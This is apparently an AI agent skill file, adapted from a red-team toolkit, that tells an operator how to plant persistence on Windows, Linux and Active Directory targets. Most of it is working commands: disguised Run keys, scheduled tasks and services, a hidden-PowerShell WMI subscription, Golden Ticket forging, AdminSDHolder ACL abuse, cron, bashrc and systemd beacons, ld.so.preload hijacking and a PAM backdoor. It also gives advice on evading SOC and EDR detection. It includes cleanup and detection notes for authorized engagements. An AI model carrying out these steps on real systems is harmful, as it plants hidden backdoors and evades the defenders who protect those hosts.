---
name: offensive-persistence
description: 'Plants persistence mechanisms on Windows and Linux targets during authorized
  red-team engagements so access survives reboots, password changes, and routine maintenance.
  Windows techniques: registry Run keys (SharPersist), scheduled tasks, WMI event
  subscriptions (fileless), DLL search-order hijacking, COM hijacking (HKCU, no admin),
  service creation, SSP DLL injection for credential harvesting, and AD-level persistence
  (Golden Ticket, Silver Ticket, AdminSDHolder ACL abuse, DCShadow, Skeleton Key). Linux
  techniques: cron/at jobs, systemd timers and services, SSH authorized_keys injection,
  shell profile backdoors, PAM module backdoors, LD_PRELOAD hijacking, LKM rootkits, web
  shells, and Git hook abuse. Each method states its privilege requirement, OPSEC cost,
  detection indicators, and cleanup procedure. Use when you need access that outlasts a
  reboot or session timeout, when layering multiple persistence at different privilege tiers,
  or when testing an organization''s persistence-detection capability. Activates for
  persistence, scheduled task, WMI subscription, registry Run, Golden Ticket, Silver Ticket,
  AdminSDHolder, DCShadow, cron job, systemd service, PAM backdoor, and LD_PRELOAD.

  '
domain: cybersecurity
subdomain: post-exploitation
tags:
- persistence
- scheduled-task
- WMI-subscription
- golden-ticket
- registry-run
- rootkit
- PAM-backdoor
- SharPersist
- ATT&CK-T1547
- ATT&CK-T1053
- ATT&CK-T1546
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1547.001
- T1053.005
- T1053.003
- T1546.003
- T1574.001
- T1574.012
- T1543.003
- T1547.005
- T1558.001
- T1556.003
- T1505.003
related_skills:
- offensive-lateral-movement
- offensive-anti-forensics
- offensive-edr-evasion
- exploiting-kerberoasting-with-impacket
---
# Offensive: Persistence

## When to Use

Use this skill when you hold code execution on a target and need access that survives reboots,
password rotations, and routine host maintenance. Persistence converts a one-time compromise
into durable access — your implant or backdoor re-establishes itself without requiring a new
initial access vector.

Select a mechanism based on three factors:

- **Privilege level** — user-level (registry Run, cron, SSH keys) vs. admin/root (services,
  WMI subscriptions, kernel modules) vs. domain admin (Golden Ticket, AdminSDHolder).
- **Stealth requirement** — WMI subscriptions and COM hijacking are quieter than services and
  scheduled tasks; LD_PRELOAD is quieter than a cron job.
- **Resilience** — layer mechanisms at different privilege tiers so that remediating one does
  not eliminate all access.

**Authorization:** document every persistence mechanism planted and its exact location (registry
path, file path, task name). You must fully remove each one during engagement cleanup.

## Prerequisites

- Code execution on the target at the required privilege level.
- For Windows: SharPersist, mimikatz, or native schtasks/reg/sc.exe.
- For Linux: crontab, systemctl, or GCC for compiling PAM/LD_PRELOAD modules.
- For AD persistence: domain admin or equivalent (Golden Ticket requires the krbtgt hash).

## The Cleanup Gate (read first — non-negotiable)

**Persistence that you cannot fully remove is a liability, not a finding.** Every mechanism
you plant must have a documented reversal procedure that you test before the engagement ends.

**NOT acceptable:**
- A kernel module rootkit with no unload/removal procedure — you have bricked the host's
  forensic baseline.
- A Golden Ticket with a 10-year lifetime that you do not flag for krbtgt rotation — that is
  a real backdoor you left behind.
- "We planted persistence" with no specifics — the blue team cannot remediate what they
  cannot find.

**IS acceptable:**
- A WMI subscription with documented filter/consumer/binding names that you remove in cleanup.
- A scheduled task with a unique, grep-able name that you delete before engagement close.
- A Golden Ticket finding with a recommendation to double-rotate the krbtgt password.

## Workflow

### Step 1 — Windows user-level persistence (no admin required)
```powershell
# Registry Run key — executes at user logon
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "C:\Users\Public\payload.exe" /f

# COM hijacking — HKCU takes precedence over HKLM, loads when COM object is instantiated
New-Item -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Value "C:\Users\Public\payload.dll" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Name "ThreadingModel" -Value "Both" -Force

# SharPersist — operational convenience for multiple methods
SharPersist.exe -t reg -c "C:\Users\Public\payload.exe" -a "" -k "hkcurun" -v "WindowsUpdate" -m add
SharPersist.exe -t schtask -c "C:\Users\Public\payload.exe" -n "OneDriveSync" -m add -o logon
```

### Step 2 — Windows admin-level persistence
```powershell
# Scheduled task as SYSTEM, nested under a legitimate-looking path
schtasks /create /tn "Microsoft\Windows\Maintenance\SecurityScan" /tr "C:\Windows\Temp\svc.exe" /sc onstart /ru SYSTEM /f

# WMI event subscription (fileless — stored in CIM repository)
$filter = Set-WmiInstance -Namespace "root\subscription" -Class "__EventFilter" -Arguments @{
    Name="CoreTelemetryFilter"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"
    Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 60 AND TargetInstance.SystemUpTime < 120"
}
$consumer = Set-WmiInstance -Namespace "root\subscription" -Class "CommandLineEventConsumer" -Arguments @{
    Name="CoreTelemetryConsumer"; CommandLineTemplate="powershell.exe -ep bypass -w hidden -f C:\ProgramData\Microsoft\telemetry.ps1"
}
Set-WmiInstance -Namespace "root\subscription" -Class "__FilterToConsumerBinding" -Arguments @{Filter=$filter; Consumer=$consumer}

# Service creation
sc create "WinDefHealthSvc" binpath= "C:\Windows\Temp\svc.exe" start= auto obj= LocalSystem
sc description "WinDefHealthSvc" "Windows Defender Health Service Monitor"
```

### Step 3 — AD-level persistence (domain admin required)
```bash
# Golden Ticket — requires krbtgt NTLM hash
impacket-secretsdump -just-dc-user krbtgt corp.local/admin:Password1@dc01.corp.local
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid S-1-5-21-XXXXXXXXXX -domain corp.local administrator
export KRB5CCNAME=administrator.ccache

# AdminSDHolder ACL abuse — SDProp propagates within 60 minutes
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=corp,DC=local" -PrincipalIdentity backdooruser -Rights All
```

### Step 4 — Linux user-level persistence
```bash
# Cron job (no root required)
(crontab -l 2>/dev/null; echo '*/15 * * * * /home/user/.config/update.sh') | crontab -

# SSH authorized_keys injection
echo "ssh-rsa AAAA...your_key... operator@redteam" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Shell profile backdoor
echo 'nohup /opt/.cache/beacon.sh &>/dev/null &' >> ~/.bashrc
```

### Step 5 — Linux root-level persistence
```bash
# Systemd service + timer
cat << 'EOF' > /etc/systemd/system/system-health.service
[Unit]
Description=System Health Monitor
[Service]
Type=simple
ExecStart=/opt/.cache/beacon.sh
Restart=on-failure
RestartSec=60
[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload && systemctl enable --now system-health.service

# LD_PRELOAD — executes in every dynamically linked process
echo "/lib/x86_64-linux-gnu/.libsec.so" >> /etc/ld.so.preload

# PAM backdoor — accepts an alternate password for any account
# Compile: gcc -shared -fPIC -o pam_backdoor.so pam_backdoor.c -lpam
# Install: cp pam_backdoor.so /lib/x86_64-linux-gnu/security/
sed -i '1a auth sufficient pam_backdoor.so' /etc/pam.d/common-auth
```

### Step 6 — Validate and document
```bash
# Reboot the target (or simulate logoff/logon) and confirm persistence fires
# Document: mechanism type, exact path/name, privilege level, cleanup command
```

## Persistence Method Reference

| Method | Privilege | OPSEC | Survives reboot | Detection (Windows) |
|--------|-----------|-------|-----------------|---------------------|
| Registry Run | User | Low stealth | Yes | Sysmon 13 |
| Scheduled task | Admin | Medium | Yes | Event 4698 |
| WMI subscription | Admin | High stealth | Yes | Sysmon 19/20/21 |
| COM hijack | User | High stealth | Yes | Sysmon 7 (ImageLoad) |
| Service | Admin | Low stealth | Yes | Event 7045 |
| SSP DLL | Admin | Medium | Yes | Event 4622 |
| Golden Ticket | DA | Very high stealth | Yes (10-year default) | 4768 anomaly |
| Cron job | User/Root | Medium | Yes | auditd / file integrity |
| Systemd timer | Root | Medium | Yes | File integrity |
| SSH key | User | Low stealth | Yes | authorized_keys monitoring |
| PAM backdoor | Root | High stealth | Yes | File integrity on pam.d |
| LD_PRELOAD | Root | High stealth | Yes | /etc/ld.so.preload check |

## Validation Gate (before reporting)

1. **Does it survive a reboot?** Actually reboot (or cycle the service/logon). If the
   persistence only works until the session ends, it is not persistence.
2. **What does the victim lose?** Durable unauthorized access at the stated privilege level.
   A Golden Ticket means every service in the domain is compromised until krbtgt rotates twice.
3. **Can you fully remove it?** Execute the cleanup procedure and verify the mechanism is gone.
   If you cannot remove it, that is a separate finding (irreversible implant risk).

## Key Concepts

| Term | Definition |
|------|-----------|
| **WMI event subscription** | Fileless persistence using CIM repository; filter+consumer+binding triad |
| **COM hijacking** | Overriding a COM object's InprocServer32 in HKCU to load a malicious DLL |
| **Golden Ticket** | A forged Kerberos TGT using the krbtgt hash; valid for any service in the domain |
| **AdminSDHolder** | AD object whose ACL is propagated to all protected groups every 60 minutes by SDProp |
| **LD_PRELOAD** | Linux mechanism that loads a shared library before any other in every dynamically linked process |
| **PAM backdoor** | A pluggable authentication module that accepts an alternate password alongside the real one |

## Tools & Systems

- **SharPersist** — multi-method Windows persistence tool (registry, scheduled task, service)
- **mimikatz** — credential extraction, Golden/Silver Ticket forging, SSP injection
- **impacket** — ticketer (Golden/Silver), secretsdump (krbtgt extraction)
- **schtasks / sc.exe / reg.exe** — native Windows persistence commands
- **systemctl / crontab** — native Linux persistence management
- **PowerSploit / PowerView** — Add-DomainObjectAcl for AdminSDHolder abuse

## Common Pitfalls

- **Not testing the reboot.** A persistence mechanism that does not fire after reboot is
  wasted effort. Always verify before moving on.
- **Planting noisy persistence first.** A service creation (Event 7045) triggers most SOC
  playbooks immediately. Start with WMI or COM hijacking; escalate only if needed.
- **Leaving Golden Tickets unreported.** A 10-year forged TGT is a real backdoor. Your report
  must explicitly recommend double krbtgt rotation.
- **Not documenting for cleanup.** The blue team needs exact paths, names, and registry keys
  to remediate. Vague descriptions waste their time and yours.
- **Modifying PAM without testing.** A broken pam.d locks out all authentication on the host.
  Test on a non-critical system or have console access as a fallback.
- **Using well-known tool names.** svc.exe, beacon.sh, payload.dll — these are signatured.
  Rename binaries and randomize hashes before deployment.

## Related Skills & Chains

- **offensive-lateral-movement** — move to a host first, then plant persistence; persistence
  without lateral movement is access on a single machine.
- **offensive-anti-forensics** — clear the evidence trail after planting persistence, including
  timestamp manipulation and log cleanup.
- **offensive-edr-evasion** — EDR will detect known persistence techniques; bypass AMSI and
  ETW before planting mechanisms that involve PowerShell or service creation.
- **exploiting-kerberoasting-with-impacket** — service account password recovery feeds into
  Silver Ticket persistence for specific services.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research on Windows persistence (Mandiant SharPersist, 2019), Kerberos ticket forging
(Metcalf, 2014), and MITRE ATT&CK Persistence tactic (TA0003).*
